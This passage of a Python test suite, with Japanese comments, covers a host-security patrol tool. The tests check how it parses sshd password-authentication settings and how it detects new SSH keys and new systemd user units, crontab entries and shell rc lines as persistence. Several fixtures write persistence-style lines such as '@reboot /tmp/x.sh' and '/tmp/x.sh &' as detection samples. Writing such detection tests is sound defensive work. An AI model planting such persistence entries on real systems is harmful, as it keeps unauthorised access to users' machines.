            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertNotIn("alice", findings[0].summary)
            self.assertNotIn("bob", findings[0].summary)
        # どちらの方式も有効でなければ誤報にしない
        self.assertEqual(check(
            "PasswordAuthentication no\nUsePAM yes\n"
            "KbdInteractiveAuthentication no\n"
            "AuthenticationMethods publickey\n"
            "Match User alice\n"
            "  AuthenticationMethods password\n"
            "Match User bob\n"
            "  AuthenticationMethods keyboard-interactive\n"), [])
        # Windows機側も同じ判定にする
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication yes\n"
            "AuthenticationMethods publickey\n"
            "Match User alice\n"
            "AuthenticationMethods keyboard-interactive\n"
            "Match User bob\n"
            "AuthenticationMethods password\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertNotIn("alice", findings[0].summary)
        self.assertNotIn("bob", findings[0].summary)

    def test_sshd_match_all_overrides_global(self):
        # Match all は条件なしで全接続に効くため、全体設定を
        # 上書きする実効値として扱う。条件付き Match と同じに
        # 読むと、無効化済みの機体でも所見が出続ける
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication yes\n"
                "Match all\n"
                "  PasswordAuthentication no\n",
                "PasswordAuthentication yes\n"
                "AuthenticationMethods password\n"
                "Match all\n"
                "  AuthenticationMethods publickey\n",
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication yes\n"
                "Match all\n"
                "  KbdInteractiveAuthentication no\n",
                # Match all の no が先なら後続の条件付き
                # 有効化は効かない
                "PasswordAuthentication yes\n"
                "Match all\n"
                "  PasswordAuthentication no\n"
                "Match User alice\n"
                "  PasswordAuthentication yes\n"):
            self.assertEqual(check(config), [], config)
            self.assertEqual(orina_patrol._sshd_finding(
                config, "windows"), [], config)
        for config in (
                "PasswordAuthentication no\n"
                "Match all\n"
                "  PasswordAuthentication yes\n",
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey\n"
                "Match all\n"
                "  AuthenticationMethods password\n",
                # 条件付き有効化が Match all より先なら
                # その接続では有効なまま
                "PasswordAuthentication yes\n"
                "Match User alice\n"
                "  PasswordAuthentication yes\n"
                "Match all\n"
                "  PasswordAuthentication no\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertNotIn("alice", findings[0].summary)
            self.assertEqual(
                [f.rule_id for f in orina_patrol._sshd_finding(
                    config, "windows")],
                ["R-ORINA-SSH-PASSWORD"], config)


    def test_sshd_match_all_usepam_overrides_global(self):
        # UsePAM も Match all 配下が全体設定を上書きする。
        # 全体だけ見ると Match all で有効化された PAM 経由の
        # パスワード認証を見逃し、無効化済みでも誤報する
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication no\nUsePAM no\n"
                "KbdInteractiveAuthentication yes\n"
                "Match all\n"
                "  UsePAM yes\n",
                "PasswordAuthentication no\n"
                "Match all\n"
                "  UsePAM yes\n",
                # AuthenticationMethods が keyboard-interactive
                # 単独でも Match all の UsePAM 有効化で通る
                "PasswordAuthentication yes\nUsePAM no\n"
                "KbdInteractiveAuthentication yes\n"
                "AuthenticationMethods keyboard-interactive\n"
                "Match all\n"
                "  UsePAM yes\n"):
            self.assertEqual(
                [f.rule_id for f in check(config)],
                ["R-ORINA-SSH-PASSWORD"], config)
        for config in (
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication yes\n"
                "Match all\n"
                "  UsePAM no\n",
                # Match all で UsePAM が無効なら keyboard-
                # interactive 単独の代替案でも通らない
                "PasswordAuthentication yes\nUsePAM yes\n"
                "KbdInteractiveAuthentication yes\n"
                "AuthenticationMethods keyboard-interactive\n"
                "Match all\n"
                "  UsePAM no\n"):
            self.assertEqual(check(config), [], config)

    def test_sshd_match_block_restriction_cancels_enable(self):
        # 同じ Match ブロックで有効化と絞り込み・無効化が
        # 重なれば、その接続ではパスワード単独では通らない。
        # ブロック単位で突き合わせず集計すると誤報になる
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                # 有効化したブロック自体が鍵必須に絞っている
                "PasswordAuthentication no\n"
                "AuthenticationMethods password\n"
                "Match User alice\n"
                "  PasswordAuthentication yes\n"
                "  AuthenticationMethods publickey\n",
                # 単独代替案のブロック自体がその方式を無効化
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  AuthenticationMethods password\n"
                "  PasswordAuthentication no\n",
                # keyboard-interactive 版も同じ
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication no\n"
                "AuthenticationMethods keyboard-interactive\n"
                "Match User alice\n"
                "  KbdInteractiveAuthentication yes\n"
                "  AuthenticationMethods publickey\n",
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication yes\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  AuthenticationMethods keyboard-interactive\n"
                "  KbdInteractiveAuthentication no\n"):
            self.assertEqual(check(config), [], config)
        # 打ち消しが無ければ見逃さない
        findings = check(
            "PasswordAuthentication no\n"
            "AuthenticationMethods publickey\n"
            "Match User alice\n"
            "  PasswordAuthentication yes\n"
            "  AuthenticationMethods password\n")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertNotIn("alice", findings[0].summary)
        # Windows機側も同じ判定にする
        for config in (
                "PasswordAuthentication no\n"
                "AuthenticationMethods password\n"
                "Match User alice\n"
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey\n",
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "AuthenticationMethods password\n"
                "PasswordAuthentication no\n"):
            self.assertEqual(orina_patrol._sshd_finding(
                config, "windows"), [], config)

    def test_sshd_trailing_comment_is_not_a_value(self):
        # 行末コメント内の語を代替案として読むと、鍵必須に
        # 絞った機体でも誤報になる。Match all の行末コメントで
        # 条件付きと誤読すると、無効化済みでも誤報になる
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey # password\n",
                "PasswordAuthentication yes\n"
                "Match all # everyone\n"
                "  PasswordAuthentication no\n"):
            self.assertEqual(check(config), [], config)
            self.assertEqual(orina_patrol._sshd_finding(
                config, "windows"), [], config)
        # コメントより前の単独代替案は見逃さない
        for config in (
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey password # note\n",
                "PasswordAuthentication no\n"
                "Match all # everyone\n"
                "  PasswordAuthentication yes\n"):
            self.assertEqual(
                [f.rule_id for f in check(config)],
                ["R-ORINA-SSH-PASSWORD"], config)
            self.assertEqual(
                [f.rule_id for f in orina_patrol._sshd_finding(
                    config, "windows")],
                ["R-ORINA-SSH-PASSWORD"], config)

    def test_sshd_bom_and_match_all_case_are_not_false_positive(self):
        # BOM 付き設定の先頭行や Match ALL / Match All を
        # 読み落とすと、無効化済みでも誤報になる
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "\ufeffPasswordAuthentication no\n",
                "PasswordAuthentication yes\n"
                "\ufeffMatch all\n"
                "  PasswordAuthentication no\n",
                "PasswordAuthentication yes\n"
                "Match ALL\n"
                "  PasswordAuthentication no\n",
                "PasswordAuthentication yes\n"
                "AuthenticationMethods password\n"
                "Match All\n"
                "  AuthenticationMethods publickey\n"):
            self.assertEqual(check(config), [], config)
            self.assertEqual(orina_patrol._sshd_finding(
                config, "windows"), [], config)
        # BOM や大文字表記の向こうで有効化された場合は見逃さない
        for config in (
                "\ufeffPasswordAuthentication yes\n",
                "PasswordAuthentication no\n"
                "Match ALL\n"
                "  PasswordAuthentication yes\n"):
            self.assertEqual(
                [f.rule_id for f in check(config)],
                ["R-ORINA-SSH-PASSWORD"], config)
            self.assertEqual(
                [f.rule_id for f in orina_patrol._sshd_finding(
                    config, "windows")],
                ["R-ORINA-SSH-PASSWORD"], config)

    def test_sshd_quoted_values_are_not_false_positive(self):
        # sshd は引数を二重引用符で囲める。"no" や Match "all"
        # を読めないと、無効化済みでも誤報になる
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                'PasswordAuthentication "no"\n',
                'PasswordAuthentication no\nUsePAM "yes"\n'
                'KbdInteractiveAuthentication "no"\n',
                'PasswordAuthentication yes\n'
                'Match "all"\n'
                '  PasswordAuthentication "no"\n',
                'PasswordAuthentication yes\n'
                'AuthenticationMethods "publickey"\n'):
            self.assertEqual(check(config), [], config)
            self.assertEqual(orina_patrol._sshd_finding(
                config, "windows"), [], config)
        # 引用符の向こうで有効化された場合は見逃さない
        for config in (
                'PasswordAuthentication "yes"\n',
                'PasswordAuthentication no\n'
                'Match User someone\n'
                '  PasswordAuthentication "yes"\n'):
            self.assertEqual(
                [f.rule_id for f in check(config)],
                ["R-ORINA-SSH-PASSWORD"], config)
            self.assertEqual(
                [f.rule_id for f in orina_patrol._sshd_finding(
                    config, "windows")],
                ["R-ORINA-SSH-PASSWORD"], config)

    def test_sshd_authentication_methods_any_is_not_restricted(self):
        # AuthenticationMethods any は「どれか1つの認証で通る」
        # 既定動作の明示で、鍵必須への絞り込みではない。有効な
        # パスワード系認証があれば単独で通るため見逃さない
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                "PasswordAuthentication yes\n"
                "AuthenticationMethods any\n",
                # UsePAM 経由の keyboard-interactive でも通る
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication yes\n"
                "AuthenticationMethods any\n",
                # 全体は鍵必須でも Match 配下の any で戻る
                "PasswordAuthentication yes\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  AuthenticationMethods any\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertNotIn("alice", findings[0].summary)
        for config in (
                # パスワード系が無効なら any でも通らない
                "PasswordAuthentication no\n"
                "AuthenticationMethods any\n",
                "PasswordAuthentication no\n"
                "AuthenticationMethods publickey\n"
                "Match User alice\n"
                "  AuthenticationMethods any\n"):
            self.assertEqual(check(config), [], config)
        # Windows機側も同じ判定にする
        findings = orina_patrol._sshd_finding(
            "PasswordAuthentication yes\n"
            "AuthenticationMethods any\n", "windows")
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-PASSWORD"])
        self.assertEqual(orina_patrol._sshd_finding(
            "PasswordAuthentication no\n"
            "AuthenticationMethods any\n", "windows"), [])

    def test_sshd_single_method_must_match_enabled_method(self):
        # AuthenticationMethods の単独代替案が一方の方式だけ
        # なら、他方の方式が有効でもその方式では通らない。
        # 方式が一致する場合だけ所見にする
        def check(config):
            return orina_patrol.check_local_sshd(
                config_paths=("/etc/ssh/sshd_config",),
                read=lambda path: config,
                glob_fn=lambda pattern: [])
        for config in (
                # keyboard-interactive 単独だがその方式は無効
                "PasswordAuthentication yes\nUsePAM yes\n"
                "KbdInteractiveAuthentication no\n"
                "AuthenticationMethods keyboard-interactive\n",
                # password 単独だがその方式は無効で、
                # keyboard-interactive は代替案に無い
                "PasswordAuthentication no\nUsePAM yes\n"
                "KbdInteractiveAuthentication yes\n"
                "AuthenticationMethods password\n",
                # Match 配下で他方だけ有効化しても通らない
                "PasswordAuthentication no\nUsePAM yes\n"
                "AuthenticationMethods password\n"
                "Match User alice\n"
                "  KbdInteractiveAuthentication yes\n"):
            self.assertEqual(check(config), [], config)
        for config in (
                # 方式が一致すれば見逃さない
                "PasswordAuthentication yes\nUsePAM yes\n"
                "KbdInteractiveAuthentication yes\n"
                "AuthenticationMethods keyboard-interactive\n",
                "PasswordAuthentication no\nUsePAM yes\n"
                "AuthenticationMethods password\n"
                "Match User alice\n"
                "  PasswordAuthentication yes\n"):
            findings = check(config)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SSH-PASSWORD"], config)
            self.assertNotIn("alice", findings[0].summary)

    def test_sshd_unreadable_config_is_unknown_not_failure(self):
        # sshd_config が所有者だけ読める権限だと巡回ユーザーでは
        # 読めず、例外で汎用の確認失敗へ落ちていた。読めない
        # 間は無効とは言えないため確認できなかった所見にする。
        # 権限を緩める提案にはしない
        def denied(path):
            raise PermissionError("denied")
        findings = orina_patrol.check_local_sshd(
            config_paths=("/etc/ssh/sshd_config",), read=denied,
            glob_fn=lambda pattern: [])
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-UNKNOWN"])
        self.assertEqual(findings[0].verdict, "boundary")
        self.assertIn("緩めず", findings[0].proposal)
        # Include 先が読めない場合も先行設定を見落とすため同じ
        files = {"/etc/ssh/sshd_config":
                 "Include /etc/ssh/sshd_config.d/*.conf\n"
                 "PasswordAuthentication no\n"}

        def read(path):
            if path in files:
                return files[path]
            raise PermissionError("denied")
        findings = orina_patrol.check_local_sshd(
            config_paths=("/etc/ssh/sshd_config",), read=read,
            glob_fn=lambda pattern:
                ["/etc/ssh/sshd_config.d/a.conf"])
        self.assertEqual([f.rule_id for f in findings],
                         ["R-ORINA-SSH-UNKNOWN"])
        # 設定自体が無い機体は従来どおり所見なし
        self.assertEqual(orina_patrol.check_local_sshd(
            config_paths=("/etc/ssh/sshd_config",),
            read=lambda path: None,
            glob_fn=lambda pattern: []), [])


class PatrolTest(unittest.TestCase):
    def test_patrol_records_findings_without_raw_values(self):
        with tempfile.TemporaryDirectory() as tmp:
            ledger_path = os.path.join(tmp, "ledger.jsonl")
            baseline_path = os.path.join(tmp, "baseline.json")
            payload = orina_patrol.patrol(
                ledger_path=ledger_path, baseline_path=baseline_path)
            rules = {f.rule_id for f in payload["findings"]}
            self.assertIn("R-ORINA-NO-BASELINE", rules)
            self.assertTrue(ledger.verify(ledger_path)["ok"])
            for finding in payload["findings"]:
                self.assertTrue(finding.task_id)
                if finding.verdict == "boundary":
                    self.assertTrue(finding.proposal)
                    self.assertTrue(finding.rollback)

    def test_broken_ledger_blocks_patrol_without_appending(self):
        # 合成のみ。台帳 verify が失敗する導入先では patrol は
        # 所見を追記せず、Windows機の指定不正と誤表示もせずに
        # 止まる。直近巡回の記録も進めない
        with tempfile.TemporaryDirectory() as tmp:
            config = os.path.join(tmp, "config.json")
            ledger_path = os.path.join(tmp, "ledger.jsonl")
            baseline_path = os.path.join(tmp, "baseline.json")
            state = os.path.join(tmp, "state.json")
            with open(config, "w", encoding="utf-8") as f:
                json.dump({}, f)
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": ["100.64.0.10"]}, f)
            prefix = [
                "--config", config, "--ledger", ledger_path,
                "--state", state, "--baseline", baseline_path]

            def run(argv):
                out, err = io.StringIO(), io.StringIO()
                code = orina_cli.main(argv, out=out, err=err)
                return code, out.getvalue(), err.getvalue()

            code, _out, err = run(
                prefix + ["patrol", "--no-secret-check"])
            self.assertEqual(code, 0, err)
            self.assertTrue(ledger.verify(ledger_path)["ok"])

            # 末尾1行だけ書き換えてチェーンを切る
            with open(ledger_path, encoding="utf-8") as f:
                lines = f.readlines()
            row = json.loads(lines[-1])
            row["result"] = "tampered"
            lines[-1] = json.dumps(
                row, ensure_ascii=False) + "\n"
            with open(ledger_path, "w", encoding="utf-8") as f:
                f.writelines(lines)
            self.assertFalse(ledger.verify(ledger_path)["ok"])
            with open(ledger_path, "rb") as f:
                ledger_before = f.read()
            timing = os.path.join(tmp, "patrol-last.json")
            timing_before = None
            if os.path.exists(timing):
                with open(timing, "rb") as f:
                    timing_before = f.read()

            code, out, err = run(
                prefix + ["patrol", "--no-secret-check"])
            self.assertEqual(code, 1)
            self.assertEqual(out, "")
            self.assertIn("記録しない", err)
            self.assertNotIn("Windows機の指定が不正", err)
            with open(ledger_path, "rb") as f:
                self.assertEqual(f.read(), ledger_before)
            timing_after = None
            if os.path.exists(timing):
                with open(timing, "rb") as f:
                    timing_after = f.read()
            self.assertEqual(timing_after, timing_before)

    def test_patrol_config_ledger_broken_verify_first(self):
        # 合成のみ。設定内の ledger 指定先が壊れている導入先では、
        # 既定台帳が正常でも patrol がそちらへ所見を追記せず、
        # 巡回記録も進めずに設定を引き継いだ verify を先に出す
        # (相対指定・既定設定の形でも同じ)
        def tamper(path):
            with open(path, encoding="utf-8") as f:
                lines = f.readlines()
            row = json.loads(lines[-1])
            row["result"] = "tampered"
            lines[-1] = json.dumps(
                row, ensure_ascii=False) + "\n"
            with open(path, "w", encoding="utf-8") as f:
                f.writelines(lines)

        def run(argv):
            out, err = io.StringIO(), io.StringIO()
            code = orina_cli.main(argv, out=out, err=err)
            return code, out.getvalue(), err.getvalue()

        saved = os.environ.pop("ORINA_HOME", None)
        try:
            with tempfile.TemporaryDirectory() as tmp:
                home = os.path.join(tmp, "home")
                os.makedirs(home)
                os.environ["ORINA_HOME"] = home
                default_ledger = os.path.join(
                    home, "ledger.jsonl")
                custom = os.path.join(
                    tmp, "custom", "ledger.jsonl")
                os.makedirs(os.path.dirname(custom))
                config_path = os.path.join(home, "config.json")
                with open(config_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"ledger": custom}, f)
                os.chmod(config_path, 0o600)
                patrol_args = ["patrol", "--no-secret-check"]

                # 指定先が正常なら所見は指定先だけへ記録される
                code, _out, err = run(patrol_args)
                self.assertEqual(code, 0, err)
                self.assertTrue(ledger.verify(custom)["ok"])
                self.assertFalse(os.path.exists(default_ledger))
                with open(custom, "rb") as f:
                    custom_bytes = f.read()
                with open(default_ledger, "wb") as f:
                    f.write(custom_bytes)
                code, _out, err = run(patrol_args)
                self.assertEqual(code, 0, err)
                with open(default_ledger, "rb") as f:
                    self.assertEqual(f.read(), custom_bytes)
                with open(custom, "rb") as f:
                    self.assertGreater(len(f.read()),
                                       len(custom_bytes))
                timing = os.path.join(
                    os.path.dirname(custom), "patrol-last.json")
                self.assertTrue(os.path.exists(timing))

                tamper(custom)
                self.assertFalse(ledger.verify(custom)["ok"])
                self.assertTrue(
                    ledger.verify(default_ledger)["ok"])
                before = {}
                for path in (config_path, custom,
                             default_ledger, timing):
                    with open(path, "rb") as f:
                        before[path] = f.read()
                for argv, verify_tail in (
                        (patrol_args, "orina verify"),
                        (["--config", config_path] + patrol_args,
                         f"orina --config {config_path} verify"),
                        (["--ledger", custom] + patrol_args,
                         f"orina --ledger {custom} verify")):
                    code, out, err = run(argv)
                    self.assertEqual(code, 1, argv)
                    self.assertEqual(out, "", argv)
                    self.assertTrue(
                        err.rstrip().endswith(verify_tail), err)
                    self.assertNotIn(
                        "Windows機の指定が不正", err, argv)
                for path, data in before.items():
                    with open(path, "rb") as f:
                        self.assertEqual(f.read(), data)

                # 相対指定は設定ファイルの場所基準で同じく止まる
                sub = os.path.join(tmp, "sub")
                os.makedirs(sub)
                with open(os.path.join(sub, "led.jsonl"),
                          "wb") as f:
                    f.write(before[custom])
                rel_config = os.path.join(sub, "config.json")
                with open(rel_config, "w",
                          encoding="utf-8") as f:
                    json.dump({"ledger": "led.jsonl"}, f)
                os.chmod(rel_config, 0o600)
                code, out, err = run(
                    ["--config", rel_config] + patrol_args)
                self.assertEqual((code, out), (1, ""))
                self.assertTrue(err.rstrip().endswith(
                    f"orina --config {rel_config} verify"), err)
                with open(os.path.join(sub, "led.jsonl"),
                          "rb") as f:
                    self.assertEqual(f.read(), before[custom])
                with open(timing, "rb") as f:
                    self.assertEqual(f.read(), before[timing])
        finally:
            if saved is None:
                os.environ.pop("ORINA_HOME", None)
            else:
                os.environ["ORINA_HOME"] = saved

    def test_baseline_registered_clears_finding(self):
        with tempfile.TemporaryDirectory() as tmp:
            baseline_path = os.path.join(tmp, "baseline.json")
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": ["100.64.0.10"]}, f)
            self.assertEqual(
                orina_patrol.check_baseline(baseline_path), [])

    def test_authorized_keys_unregistered_key_is_boundary(self):
        # init 後に足された未登録の鍵は、ログインに使われる前でも
        # 巡回で boundary になる。登録済みだけ・鍵が減った分・
        # 指紋未登録の baseline・既定の置き場にファイル無しは沈黙し、
        # 明示指定の置き場が無い・形の崩れた行は UNKNOWN になる。
        # 指紋や鍵本文は所見へ残らない
        import base64 as _b64

        def key_line(seed):
            blob = (11).to_bytes(4, "big") + b"ssh-ed25519" + seed * 32
            return "ssh-ed25519 " + _b64.b64encode(blob).decode()

        with tempfile.TemporaryDirectory() as tmp:
            keys = os.path.join(tmp, "authorized_keys")
            with open(keys, "w", encoding="utf-8") as f:
                f.write(key_line(b"a") + "\n")
            known, skipped = orina_patrol.guardian.\
                authorized_key_fingerprints([keys])
            self.assertEqual(skipped, 0)
            baseline_path = os.path.join(tmp, "baseline.json")
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": [],
                           "known_fingerprints": known}, f)
            check = orina_patrol.check_authorized_keys
            self.assertEqual(check(baseline_path, paths=[keys]), [])
            with open(keys, "a", encoding="utf-8") as f:
                f.write(key_line(b"b") + "\n")
            findings = check(baseline_path, paths=[keys])
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-AUTHORIZED-KEY-NEW"])
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn("SHA256:", findings[0].summary)
            with open(keys, "w", encoding="utf-8") as f:
                f.write(key_line(b"a") + "\nnot-a-key-line\n")
            findings = check(baseline_path, paths=[keys])
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-AUTHORIZED-KEY-UNKNOWN"])
            missing = os.path.join(tmp, "absent")
            findings = check(baseline_path, paths=[missing])
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-AUTHORIZED-KEY-UNKNOWN"])
            # 既定の置き場に無ければ沈黙 (別構成を毎回鳴らさない)
            self.assertEqual(check(baseline_path, home=tmp), [])
            # 指紋未登録の baseline では判定材料が無く沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": ["100.64.0.10"]}, f)
            self.assertEqual(check(baseline_path, paths=[keys]), [])

    def test_user_units_unregistered_or_altered_is_boundary(self):
        # init 後に足された systemd user ユニット・既存ユニットの
        # 書き換え・.wants への有効化リンク・drop-in 追加は、
        # ログインなしの永続化として巡回で boundary になる。
        # 0件登録済みでも最初の追加を検知し、登録済みだけ・
        # 減った分・登録が無い旧 baseline は沈黙、FIFO は
        # 固まらず UNKNOWN。名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            units = os.path.join(tmp, "units")
            os.makedirs(units)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_user_units": hashes}, f)

            check = orina_patrol.check_user_units
            write_baseline(guardian.user_unit_hashes([units]))
            self.assertEqual(check(baseline_path, dirs=[units]), [])
            service = os.path.join(units, "job.service")
            with open(service, "w", encoding="utf-8") as f:
                f.write("[Service]\nExecStart=/bin/true\n")
            findings = check(baseline_path, dirs=[units])
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-USER-UNIT-NEW"])
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn("job.service", findings[0].summary)
            self.assertNotIn("/bin/true", findings[0].summary)
            # 登録し直せば沈黙し、書き換えと有効化で再び鳴る
            write_baseline(guardian.user_unit_hashes([units]))
            self.assertEqual(check(baseline_path, dirs=[units]), [])
            with open(service, "a", encoding="utf-8") as f:
                f.write("ExecStartPost=/bin/false\n")
            wants = os.path.join(units, "default.target.wants")
            os.makedirs(wants)
            os.symlink("../job.service",
                       os.path.join(wants, "job.service"))
            dropin = os.path.join(units, "job.service.d")
            os.makedirs(dropin)
            with open(os.path.join(dropin, "x.conf"), "w",
                      encoding="utf-8") as f:
                f.write("[Service]\nExecStart=\n")
            findings = check(baseline_path, dirs=[units])
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-USER-UNIT-NEW"])
            self.assertEqual(findings[0].count, 3)
            # 減る分は無効化方向で沈黙
            os.remove(service)
            os.remove(os.path.join(wants, "job.service"))
            os.remove(os.path.join(dropin, "x.conf"))
            self.assertEqual(check(baseline_path, dirs=[units]), [])
            # 登録が無い旧 baseline では判定材料が無く沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            with open(service, "w", encoding="utf-8") as f:
                f.write("[Service]\nExecStart=/bin/true\n")
            self.assertEqual(check(baseline_path, dirs=[units]), [])
            # FIFO へ差し替わっても固まらず UNKNOWN
            write_baseline([])
            os.remove(service)
            if hasattr(os, "mkfifo"):
                os.mkfifo(service)
                findings = check(baseline_path, dirs=[units])
                self.assertEqual([f.rule_id for f in findings],
                                 ["R-ORINA-USER-UNIT-UNKNOWN"])

    def test_crontab_unregistered_or_altered_is_boundary(self):
        # init 後に足された crontab の行・既存行の書き換えは、
        # 実行時刻が来る前の永続化として巡回で boundary になる。
        # 0件登録済みでも最初の追加を検知し、登録済みだけ・
        # 減った分・登録が無い旧 baseline・crontab 未設置は
        # 沈黙、読めない場合は UNKNOWN。行の中身は所見へ残らない
        import subprocess as _sp
        guardian = orina_patrol.guardian

        def runner(text, rc=0, err=""):
            return lambda *a, **k: _sp.CompletedProcess(
                a[0], rc, text, err)

        with tempfile.TemporaryDirectory() as tmp:
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_crontab": hashes}, f)

            check = orina_patrol.check_crontab
            base = "# header\nPATH=/usr/bin\n0 3 * * * /bin/true\n"
            write_baseline(guardian.crontab_hashes(runner(base)))
            self.assertEqual(check(baseline_path,
                                   runner=runner(base)), [])
            added = base + "@reboot /tmp/x.sh\n"
            findings = check(baseline_path, runner=runner(added))
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-CRONTAB-NEW"])
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn("/tmp/x.sh", findings[0].summary)
            altered = base.replace("/bin/true", "/bin/false")
            findings = check(baseline_path, runner=runner(altered))
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-CRONTAB-NEW"])
            # 減る分は無効化方向で沈黙。未設置も空として沈黙
            self.assertEqual(check(baseline_path,
                                   runner=runner("")), [])
            write_baseline([])
            self.assertEqual(check(
                baseline_path,
                runner=runner("", 1, "no crontab for user")), [])
            findings = check(baseline_path, runner=runner(added))
            self.assertEqual(findings[0].count, 3)
            # 読めない場合は UNKNOWN
            findings = check(
                baseline_path,
                runner=runner("", 1, "permission denied"))
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-CRONTAB-UNKNOWN"])
            # 登録が無い旧 baseline では判定材料が無く沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path,
                                   runner=runner(added)), [])

    def test_shell_rc_unregistered_or_altered_is_boundary(self):
        # init 後に足されたシェル起動ファイルの行・既存行の
        # 書き換えは、次にシェルを開く前の永続化として巡回で
        # boundary になる。0件登録済みでも最初の追加を検知し、
        # 登録済みだけ・減った分・登録が無い旧 baseline は
        # 沈黙、FIFO は固まらず UNKNOWN。行の中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            os.makedirs(home)
            rc = os.path.join(home, ".bashrc")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_shell_rc": hashes}, f)

            check = orina_patrol.check_shell_rc
            with open(rc, "w", encoding="utf-8") as f:
                f.write("# comment\nexport PATH=/usr/bin\n")
            write_baseline(guardian.shell_rc_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            with open(rc, "a", encoding="utf-8") as f:
                f.write("/tmp/x.sh &\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SHELL-RC-NEW"])
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn("/tmp/x.sh", findings[0].summary)
            # 既存行の書き換えも未登録として数える
            with open(rc, "w", encoding="utf-8") as f:
                f.write("export PATH=/tmp\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # 減る分は無効化方向で沈黙。0件登録済みでは
            # 新規ファイルの行を数える
            os.remove(rc)
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            with open(os.path.join(home, ".zshrc"), "w",
                      encoding="utf-8") as f:
                f.write("true\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(findings[0].count, 1)
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(os.path.join(home, ".zshrc"))
            if hasattr(os, "mkfifo"):
                os.mkfifo(os.path.join(home, ".zshrc"))
                findings = check(baseline_path, home=home)
